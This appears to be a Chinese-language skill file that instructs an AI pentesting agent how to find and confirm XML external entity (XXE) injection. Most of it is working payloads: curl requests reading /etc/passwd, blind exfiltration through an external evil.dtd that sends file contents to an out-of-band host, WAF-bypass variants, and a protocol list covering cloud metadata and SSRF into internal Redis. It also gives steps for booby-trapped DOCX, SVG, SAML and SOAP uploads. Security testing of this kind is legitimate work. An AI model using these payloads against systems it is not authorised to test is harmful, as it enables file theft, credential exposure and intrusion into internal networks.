---
name: web-xxe-deep
description: 判断 XML 解析接口是否存在 XXE（外部实体注入）时调用。含带内读文件、盲 XXE 外带、参数实体绕过、DOCX/SVG 间接注入——XXE 的核心是"必须证明文件被读到或带外收到请求"，本 skill 给的就是这套判定。
---

# XXE 深挖（XML 外部实体注入）

**适用**：接口接收 XML 的，或接收可解析为 XML 的格式（DOCX/XLSX/SVG/PDF/SOAP/RSS/SAML）。

**核心判定原则**：XXE **必须靠"文件内容回显"或"带外交互"证明**。仅"解析报错"或"响应变慢"不算确认。

---

## 一、先找 XML 入口

```bash
# 1. Content-Type 是 xml 的接口
# 2. 接受文件上传且解析 Office/图片的接口（DOCX/XLSX/SVG）
# 3. SOAP 端点
# 4. SAML 断言（/saml/acs、/Shibboleth.sso）
# 5. 任何 body 里出现 <?xml 的请求
```

```bash
# 用 traffic 库找
traffic_search(host="TARGET", body_contains="<?xml")
traffic_search(host="TARGET", body_contains="soap:")
```

---

## 二、带内 XXE（有回显，优先尝试）

```bash
# 基线请求（正常 XML）
curl -s -X POST http://TARGET/api/parse \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><root><name>test</name></root>'

# 注入：读 /etc/passwd
curl -s -X POST http://TARGET/api/parse \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><name>&xxe;</name></root>'
```

**判定**：响应里出现 `root:x:0:0` → **确认**。

### 2.1 读不到时的常见原因与对策

| 现象 | 原因 | 对策 |
|---|---|---|
| 实体未被替换（原样返回 `&xxe;`） | 未启用 DTD 或实体 | 换参数实体（见 4.1） |
| 报错 `Entity not defined` | 禁止 DTD | 试外部 DTD 引入 |
| 空返回 | 解析器不解析 DOCTYPE | 换 blind 外带（第三节） |
| 只回显前半段 | 输出长度限制 | 用 `php://filter` base64 读（见 2.2） |

### 2.2 读二进制 / 特殊字符文件（base64 绕过）

```xml
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]>
<root><name>&xxe;</name></root>
```

Java 场景用 `file://` + 报错回显，或 `jar:`/`netdoc:` 协议。

---

## 三、盲 XXE（无回显，靠带外验证）

**必须先拿到 OOB 域名**：

```bash
# 用 interactsh 拿临时域名（本机已装）
interactsh-client -v
# 记下返回的 xxx.oast.pro 域名，命令保持运行，另开终端做注入
```

或自建：
```bash
# 在自己控制的公网主机上
python3 -m http.server 8000     # 看有没有请求打进来
# 或用 DNS：dig 记录查询
```

### 3.1 DNS 外带（最可靠，不受出网限制影响）

```xml
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "http://UNIQUE.oast.pro/x">]>
<root><name>&xxe;</name></root>
```

**判定**：interactsh 收到 DNS 查询 → **确认存在 XXE**（至少能发起外部请求）。

### 3.2 HTTP 外带 + 数据带出

```xml
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % dtd SYSTEM "http://UNIQUE.oast.pro/evil.dtd">
  %dtd;
]>
<root><name>test</name></root>
```

在自控服务上放 `evil.dtd`：
```dtd
<!ENTITY % all "<!ENTITY send SYSTEM 'http://UNIQUE.oast.pro/?d=%file;'>">
%all;
```

**注意**：文件内容含换行会截断 URL，实际常用 `php://filter/convert.base64-encode` 包一层。

### 3.3 参数实体（`%` 而非 `&`）

盲 XXE 的核心技巧：document 内部不能直接用参数实体引用另一个实体的值，必须走**外部 DTD**。

```xml
<!-- 错误（多数解析器拒绝） -->
<!DOCTYPE root [<!ENTITY % a SYSTEM "file:///etc/passwd"> <!ENTITY b "%a;">]>

<!-- 正确：外部 DTD 中转 -->
<!DOCTYPE root [<!ENTITY % remote SYSTEM "http://UNIQUE.oast.pro/x.dtd"> %remote;]>
```

---

## 四、绕过 WAF / 解析限制

### 4.1 变形技巧

```xml
<!-- UTF-16 编码 -->
<?xml version="1.0" encoding="UTF-16"?>
（body 用 UTF-16LE 编码发送）

<!-- 分段拼接 SYSTEM 关键字 -->
<!DOCTYPE r [<!ENTITY % a "SYS"> <!ENTITY % b "TEM"> <!ENTITY % c "%a;%b;">]>

<!-- XInclude（部分解析器支持，不需要 DOCTYPE） -->
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</root>

<!-- 参数实体嵌套绕过关键字过滤 -->
<!DOCTYPE r [
  <!ENTITY % a "file:///etc/passwd">
  <!ENTITY % b "<!ENTITY &#x25; c SYSTEM '%a;'>">
  %b;
  %c;
]>
```

### 4.2 协议矩阵

```
file:///etc/passwd                     Linux 文件
file:///c:/windows/win.ini             Windows 文件
php://filter/convert.base64-encode/resource=index.php    PHP
expect://id                            需要 expect 扩展
jar:http://host/x.jar!/                 Java
netdoc:///etc/passwd                    Java 旧版
gopher://127.0.0.1:6379/_...            SSRF 组合打内网
http://169.254.169.254/latest/meta-data/  云元数据
```

---

## 五、间接入口（最容易被漏掉）

### 5.1 DOCX / XLSX（本质是 ZIP + XML）

```bash
# 解压 → 改 word/document.xml → 重打包 → 上传
mkdir -p /tmp/docx && cd /tmp/docx
unzip -q original.docx
# 在 word/document.xml 开头插入 DOCTYPE 与实体引用
python3 - <<'EOF'
p='word/document.xml'
s=open(p,encoding='utf-8').read()
payload='<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
s=s.replace('<w:document', payload+'\n<w:document',1)
s=s.replace('<w:t>','<w:t>&xxe;',1) if False else s
open(p,'w',encoding='utf-8').write(s)
EOF
# 注意：真正的注入点是把 &xxe; 放进会回显的文本节点
zip -r ../evil.docx . -x '.*'
```

### 5.2 SVG（图片处理 / 头像上传 / 缩略图生成）

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200">
  <text x="10" y="20">&xxe;</text>
</svg>
```

### 5.3 SAML 断言

```
SAML 里 <saml:Assertion> 是 XML，可在 NameID 处注入实体，
或者用 XXE 读 IdP 私钥 / 用户库。
注意：多数 IdP 已禁用 DTD，成功率低，但值得一试。
```

### 5.4 SOAP

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
    <GetUser><name>&xxe;</name></GetUser>
  </soap:Body>
</soap:Envelope>
```

---

## 六、取证与写回

```
vulnclass = "xxe"

severity:
  critical → 读到 /etc/passwd 之外的敏感文件（私钥、配置、DB 凭据）、能配合 SSRF 打内网
  high     → 读到 /etc/passwd、能发起任意外带请求
  medium   → 仅 DNS 外带成功（证明能发请求但没读到文件）
  low      → 仅解析行为异常
```

**证据要求**：
```
带内：traffic_refs = [{role:"proof", note:"含实体的请求 + 回显的 root:x:0:0"}]
盲 XXE：需要 OOB 接收记录（interactsh 输出），在 evidence 里贴 DNS/HTTP 命中日志
```

盲 XXE 的 evidence 写法：
```
evidence: "interactsh 收到 DNS 查询：xxx.oast.pro (A 记录) at 2026-xx-xx 12:34:56，
证明 XML 解析器解析了外部实体并向外发起请求。请求体：<!ENTITY xxe SYSTEM \"http://xxx.oast.pro/x\">"
```

排除时：
```
record_fact(
  summary="<接口> 未发现 XXE",
  detail="试过：带内 file:// 读 /etc/passwd（返回原样实体未解析）、php://filter base64、参数实体外部 DTD 盲注 + interactsh（无 DNS 命中）、XInclude、UTF-16 编码变形；文档解析器似乎禁用了 DTD",
  confidence="inferred"
)
```

---

## 七、完成定义

- [ ] 已找到 XML 入口（Content-Type: xml / SOAP / SAML / DOCX / SVG）
- [ ] 带内 XXE 试过：`file://` 读 passwd + `php://filter` base64
- [ ] 带内失败时：已拿到 OOB 域名，试过 DNS 外带 + 参数实体外部 DTD
- [ ] 若入口是文件上传：DOCX/SVG 间接注入已试
- [ ] **确认标准**：文件内容回显 OR OOB 收到命中，二者必居其一
- [ ] 确认 → `report_finding`（盲 XXE 需在 evidence 里贴 OOB 日志）
- [ ] 排除 → `record_fact` 列明试过的协议与编码
